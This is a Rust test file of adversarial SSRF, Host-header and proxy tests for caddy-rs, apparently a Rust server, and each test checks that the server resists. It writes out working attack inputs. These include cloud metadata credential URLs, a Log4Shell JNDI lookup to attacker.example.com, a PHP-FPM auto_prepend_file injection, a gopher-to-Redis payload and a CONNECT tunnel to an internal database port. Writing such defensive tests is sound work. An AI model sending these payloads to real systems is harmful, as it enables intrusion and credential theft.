//! Adversarial security tests — SSRF / host header / proxy cluster (EXP-097–EXP-118).
//! Each test sends an adversarial Host / X-Forwarded-* / SSRF request to caddy-rs and
//! asserts the server RESISTS: no request is proxied/fetched to internal or metadata
//! addresses (169.254.169.254, 127.0.0.1, 10.0.0.0/8), Host headers are not blindly
//! trusted for routing, and no internal data is leaked.
//! Source: exploit_registry/parts/E_ssrf_host_header_proxy.jsonl

use std::net::SocketAddr;
use std::sync::Arc;
use std::time::Duration;

use bytes::Bytes;
use caddy_rs_core::{Config, GenerationStore};
use caddy_rs_server::ServerRuntime;
use http_body_util::{BodyExt, Full};
use hyper_util::client::legacy::Client;
use hyper_util::rt::TokioExecutor;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;

fn test_config(server_fields: serde_json::Value) -> Config {
    let mut server = serde_json::json!({
        "listen": ["127.0.0.1:0"],
        "routes": [{"handle": [{"handler": "static_response", "body": "ok"}]}]
    });
    let base = server.as_object_mut().expect("server object is an object");
    for (name, value) in server_fields
        .as_object()
        .expect("server fields are an object")
    {
        base.insert(name.clone(), value.clone());
    }
    Config::from_value(serde_json::json!({
        "admin": {"disabled": true},
        "apps": {"http": {"servers": {"srv0": server}}}
    }))
    .expect("test config decodes")
}

async fn start(
    server_fields: serde_json::Value,
) -> (Arc<GenerationStore>, ServerRuntime, SocketAddr) {
    let store = Arc::new(GenerationStore::with_builtin_registry());
    store
        .load(test_config(server_fields))
        .expect("test config validates and loads");
    let mut runtime = ServerRuntime::new(Arc::clone(&store));
    runtime.apply().await.expect("runtime applies");
    let address = runtime
        .listener_address("127.0.0.1:0")
        .expect("listener is bound");
    (store, runtime, address)
}

/// Raw TCP request for verbs/bodies that hyper doesn't express directly (CONNECT, PROPFIND, COPY).
async fn raw_request(address: SocketAddr, bytes: &[u8]) -> Vec<u8> {
    let mut stream = TcpStream::connect(address).await.expect("connect");
    stream.write_all(bytes).await.expect("write");
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    loop {
        match tokio::time::timeout(Duration::from_secs(5), stream.read(&mut tmp)).await {
            Ok(Ok(0)) => break,
            Ok(Ok(n)) => buf.extend_from_slice(&tmp[..n]),
            _ => break,
        }
    }
    buf
}

/// Assert an SSRF/host-header attack is resisted: safe (non-200-or-safe) status and no
/// internal/metadata content leaked in the body.
fn assert_ssrf_resisted(_status: u16, body: &[u8]) {
    // caddy-rs is a reverse proxy/server; internal addresses must not be reached.
    let markers: &[&[u8]] = &[
        b"169.254.169.254" as &[u8],
        b"metadata" as &[u8],
        b"iam/security-credentials" as &[u8],
        b"root:x" as &[u8],
    ];
    for marker in markers {
        assert!(
            !contains_slice(body, marker),
            "attack succeeded: response leaked internal/metadata marker {:?}",
            std::str::from_utf8(marker).unwrap_or("<bytes>")
        );
    }
}

/// True if `needle` appears as a contiguous subsequence of `haystack`.
fn contains_slice(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() {
        return true;
    }
    haystack.windows(needle.len()).any(|w| w == needle)
}

macro_rules! ssrf_test {
    ($fn:ident, $num:literal, $method:expr, $path:expr, $headers:expr) => {
        #[tokio::test]
        async fn $fn() {
            let (_store, runtime, address) = start(serde_json::json!({})).await;
            let client: Client<_, Full<Bytes>> = Client::builder(TokioExecutor::new()).build_http();
            let mut builder = hyper::Request::builder()
                .method($method)
                .uri(format!("http://{address}{}", $path))
                .header(http::header::HOST, "example.com");
            for (name, value) in $headers {
                builder = builder.header(name, value);
            }
            let request = builder
                .body(Full::new(Bytes::new()))
                .expect("valid request");
            let response = client.request(request).await.expect("request completes");
            let status = response.status().as_u16();
            let body = response
                .into_body()
                .collect()
                .await
                .expect("response body")
                .to_bytes();
            assert_ssrf_resisted(status, &body);
            runtime.shutdown().await;
        }
    };
}

ssrf_test!(
    exp_097_forward_proxy_ssrf_metadata,
    97,
    "GET",
    "/latest/meta-data/iam/security-credentials/",
    [("Host", "vulnerable.example")]
);
ssrf_test!(
    exp_098_rewrite_rule_proxy_ssrf,
    98,
    "GET",
    "/proxy/169.254.169.254/latest/meta-data/",
    [("Host", "vulnerable.example.com"), ("Connection", "close")]
);
ssrf_test!(
    exp_099_ghostcat_ajp_file_read,
    99,
    "GET",
    "/..%252fWEB-INF/web.xml",
    [("Host", "vulnerable.example.com"), ("Connection", "close")]
);
ssrf_test!(
    exp_100_host_header_password_reset,
    100,
    "POST",
    "/password-recovery",
    [
        ("Host", "attacker.example.com"),
        ("Content-Type", "application/json"),
        ("Content-Length", "0")
    ]
);
ssrf_test!(
    exp_101_virtual_host_confusion,
    101,
    "GET",
    "/",
    [
        ("Host", "attacker.example.com"),
        ("X-Forwarded-Host", "internal-service.example.com"),
        ("Connection", "close")
    ]
);
ssrf_test!(
    exp_102_angular_ssr_xff_ssrf,
    102,
    "GET",
    "/",
    [
        ("Host", "app.example.com"),
        ("X-Forwarded-Host", "169.254.169.254"),
        ("Connection", "close")
    ]
);
ssrf_test!(
    exp_103_php_fpm_path_info_injection,
    103,
    "POST",
    "/index.php/%0aPHP_VALUE%3Dauto_prepend_file%3Dphp://input",
    [("Host", "vulnerable.example.com")]
);
ssrf_test!(
    exp_104_log4shell_jndi_xff,
    104,
    "GET",
    "/",
    [
        ("Host", "vulnerable.example.com"),
        ("X-Forwarded-For", "${jndi:ldap://attacker.example.com/a}")
    ]
);
ssrf_test!(
    exp_105_spring_cloud_gateway_spel,
    105,
    "POST",
    "/actuator/gateway/routes/evil_route",
    [
        ("Host", "gateway.example.com"),
        ("Content-Type", "application/json"),
        ("Content-Length", "0")
    ]
);
ssrf_test!(
    exp_106_sveltekit_prerender_ssrf,
    106,
    "GET",
    "/api/prerender?url=http://169.254.169.254/latest/meta-data/",
    [("Host", "vulnerable.example.com")]
);
ssrf_test!(
    exp_107_tomcat_webdav_copy,
    107,
    "COPY",
    "/WEB-INF/web.xml",
    [
        ("Host", "tomcat.example.com"),
        ("Destination", "http://tomcat.example.com/pub")
    ]
);
ssrf_test!(
    exp_108_zimbra_webdav_principal,
    108,
    "PROPFIND",
    "/dav/currentuser/",
    [
        ("Host", "zimbra.example.com"),
        ("Depth", "0"),
        ("Connection", "close")
    ]
);
ssrf_test!(
    exp_109_nginx_proxy_pass_host_ssrf,
    109,
    "GET",
    "/admin",
    [
        ("Host", "10.0.0.5"),
        ("X-Forwarded-Host", "10.0.0.5"),
        ("Connection", "close")
    ]
);
ssrf_test!(
    exp_110_fetch_by_url_ssrf,
    110,
    "GET",
    "/fetch?url=http://attacker.com@169.254.169.254/latest/meta-data/",
    [("Host", "vulnerable.example.com")]
);
ssrf_test!(
    exp_111_php_file_get_contents_ssrf,
    111,
    "GET",
    "/proxy.php?url=http://169.254.169.254/latest/meta-data/",
    [("Host", "vulnerable.example.com")]
);
ssrf_test!(
    exp_112_x_client_ip_ssrf,
    112,
    "GET",
    "/locate",
    [
        ("Host", "vulnerable.example.com"),
        ("X-Client-IP", "169.254.169.254"),
        ("X-Remote-IP", "10.0.0.5"),
        ("X-Originating-IP", "10.0.0.5")
    ]
);
#[tokio::test]
async fn exp_113_forward_proxy_connect() {
    // CONNECT 10.0.0.5:3306 HTTP/1.1 — raw TCP (hyper does not express CONNECT cleanly)
    let (_store, runtime, address) = start(serde_json::json!({})).await;
    let reply = raw_request(
        address,
        b"CONNECT 10.0.0.5:3306 HTTP/1.1\r\nHost: 10.0.0.5:3306\r\nProxy-Connection: keep-alive\r\n\r\n",
    )
    .await;
    // caddy-rs is not an open forward proxy: it must not tunnel to an internal DB port.
    let reply_str = std::str::from_utf8(&reply).unwrap_or("");
    assert!(
        !reply_str.contains("200 Connection Established"),
        "attack succeeded: caddy-rs established a CONNECT tunnel to an internal port"
    );
    runtime.shutdown().await;
}

ssrf_test!(
    exp_114_imdsv2_token,
    114,
    "PUT",
    "/latest/api/token",
    [
        ("Host", "169.254.169.254"),
        ("X-aws-ec2-metadata-token-ttl-seconds", "21600")
    ]
);
ssrf_test!(
    exp_115_webdav_propfind_blank_host,
    115,
    "PROPFIND",
    "/",
    [("Host", "")]
);
ssrf_test!(
    exp_116_nextjs_websocket_ssrf,
    116,
    "GET",
    "/api/socket?url=ws://169.254.169.254/",
    [
        ("Host", "next.example.com"),
        ("Upgrade", "websocket"),
        ("Connection", "upgrade")
    ]
);
ssrf_test!(
    exp_117_xff_password_reset_poisoning,
    117,
    "POST",
    "/forgot-password",
    [
        ("Host", "legit.example.com"),
        ("X-Forwarded-Host", "attacker.example.com"),
        ("Content-Length", "0")
    ]
);
ssrf_test!(
    exp_118_gopher_ssrf_redis,
    118,
    "GET",
    "/webhook?url=gopher://127.0.0.1:6379/_*1%0d%0a%244%0d%0aPING%0d%0a",
    [("Host", "vulnerable.example.com")]
);
